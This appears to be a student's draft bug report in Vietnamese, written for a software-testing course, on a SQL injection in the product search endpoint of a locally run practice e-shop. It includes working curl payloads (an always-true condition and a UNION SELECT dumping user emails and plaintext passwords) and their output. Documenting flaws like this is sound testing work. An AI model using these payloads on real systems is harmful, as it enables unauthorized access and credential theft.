<!-- Bản nháp issue cho repo d1nhnguyen/eshop-sut. Đã đối chiếu với 115 issue có sẵn ngày 01/12/2026: chưa có issue nào về nội dung này. Sinh viên tự tạo issue bằng tay. -->

**Tiêu đề:** [API] [BUG-71] [SEC-05] SQL injection ở GET /api/products?search=: đọc được email và mật khẩu của mọi tài khoản mà không cần đăng nhập

**Nhãn:** `HW05` (repo `d1nhnguyen/eshop-sut` chưa có nhãn này; cần tạo trước), `bug`

**Người báo:** 23120031 · **Ngày:** 2026-12-01 · **Thành phần:** Backend – `GET /api/products?search=` · **Mức độ / Ưu tiên:** Critical / Cao · **Tái hiện được:** Luôn luôn

**Loại:** Lỗi bảo mật · **Yêu cầu liên quan:** SEC-05; FR-05 (tìm kiếm theo tên sản phẩm)

## Môi trường

| | |
|---|---|
| SUT | EShop backend (`eshop-sut-main/backend`), bật bằng `node server.js`, cổng 3000 |
| Phiên bản SUT | `d1nhnguyen/eshop-sut`, commit `85af3ba` (bản `eshop-sut-main` chạy local; `backend/server.js` và `backend/database.js` trùng từng byte với commit này: blob `34f55a2` và `bd11e99`) |
| Node.js | v22.23.4 (express ^5.2.1, sqlite3 ^6.0.1, jsonwebtoken ^9.0.3) |
| Hệ điều hành | Ubuntu 24.04.5 LTS, kernel 7.0.0-44, máy `home` (Dell Latitude 3520) |
| Dữ liệu | Backend vừa khởi động lại: 2 user, 5 sản phẩm, 0 đơn hàng |
| Công cụ | `curl` trên chính máy chạy backend |

## Các bước tái hiện

1. Đối chứng, từ khóa không khớp gì:
   ```
   curl -s -G http://localhost:3000/api/products --data-urlencode 'search=zzz'
   ```
2. Một dấu nháy đơn:
   ```
   curl -s -G http://localhost:3000/api/products --data-urlencode "search=a'b"
   ```
3. Điều kiện luôn đúng:
   ```
   curl -s -G http://localhost:3000/api/products --data-urlencode "search=zzz' OR '1'='1' --"
   ```
4. `UNION` sang bảng `users`:
   ```
   curl -s -G http://localhost:3000/api/products --data-urlencode "search=zzz' UNION SELECT id,email,password,role,null,null FROM users --"
   ```

Không lệnh nào gửi token.

## Kết quả mong đợi

Trích nguyên văn README của SUT, bảng Yêu cầu Bảo mật:

> | SEC-05 | Truy vấn CSDL phải dùng Parameterized Query, không nối chuỗi trực tiếp. |

Và FR-05: "Thanh tìm kiếm tìm theo tên sản phẩm."

Từ khóa phải được coi là dữ liệu: bước 2, 3, 4 phải trả `[]` (không có sản phẩm nào tên như vậy), mã 200.

## Kết quả thực tế

| Bước | Thực tế |
|---|---|
| 1 | `[]`, HTTP 200 |
| 2 | **HTTP 500**, body `<h1>Database Error</h1><p>SQLITE_ERROR: near "b": syntax error</p>` |
| 3 | HTTP 200, trả về **cả 5 sản phẩm** |
| 4 | HTTP 200, trả về **mọi dòng của bảng `users`**, đặt trong khuôn sản phẩm |

Output của bước 4 (rút gọn):

```
[{"id":1,"name":"admin@eshop.com","price":"Admin123!","description":"admin","imageUrl":null,"category_id":null},
 {"id":2,"name":"test@eshop.com","price":"Test1234!","description":"user","imageUrl":null,"category_id":null}, ...]
```

Từ khóa được ghép thẳng vào câu SQL, nên người gọi viết được câu truy vấn tùy ý. Thông báo lỗi của SQLite cũng lộ ra ngoài.

## Mức độ nghiêm trọng

**Critical / Cao.** Một request GET công khai, không cần tài khoản, lấy được email và mật khẩu dạng rõ của mọi người dùng, kể cả admin; từ đó chiếm được quyền admin. Vi phạm trực tiếp SEC-05. Phần ghi/xóa dữ liệu qua lỗi này chưa được thử.

## Bằng chứng

- Lệnh và output đầy đủ của lần tái hiện ngày 01/12/2026: [`evidence/bugs/BUG-71_sql_injection_tim_kiem.log`](https://github.com/d1nhnguyen/HW05_23120031/blob/main/evidence/bugs/BUG-71_sql_injection_tim_kiem.log)
- Script tái hiện: [`scripts/bugs/tai_hien.sh`](https://github.com/d1nhnguyen/HW05_23120031/blob/main/scripts/bugs/tai_hien.sh)
- Lần quan sát đầu tiên (30/11/2026, chỉ bước 2): [`report/01_khao_sat_endpoint.md`](https://github.com/d1nhnguyen/HW05_23120031/blob/main/report/01_khao_sat_endpoint.md), mục 1.2. Bước 3 và 4 được thử lần đầu ở lần tái hiện này.

## Issue liên quan

- #66 `[GUI] [BUG-20] [FR-05]`: từ khóa tìm kiếm được render như HTML ở giao diện (SEC-04). Đó là lỗi hiển thị phía trình duyệt; issue này là lỗi ghép chuỗi SQL phía backend, cùng ô tìm kiếm nhưng khác nguyên nhân.
- BUG-70: mật khẩu lưu dạng rõ, làm hậu quả của lỗi này nặng hơn.

## Ảnh cần đính kèm (sinh viên tự chụp)

Ảnh sinh viên đã chụp ngày 02/12/2026, kéo vào issue theo thứ tự: `evidence/bugs/BUG-71_01_loi_500.png`, `evidence/bugs/BUG-71_02_union_doc_users.png`. Danh sách dưới đây là gợi ý ban đầu.

1. Terminal: lệnh ở bước 2 và trang lỗi `SQLITE_ERROR`.
2. Terminal: lệnh ở bước 4 và output có `admin@eshop.com` cùng mật khẩu.
3. (Tùy chọn) Ô tìm kiếm của frontend web với từ khóa `a'b`.
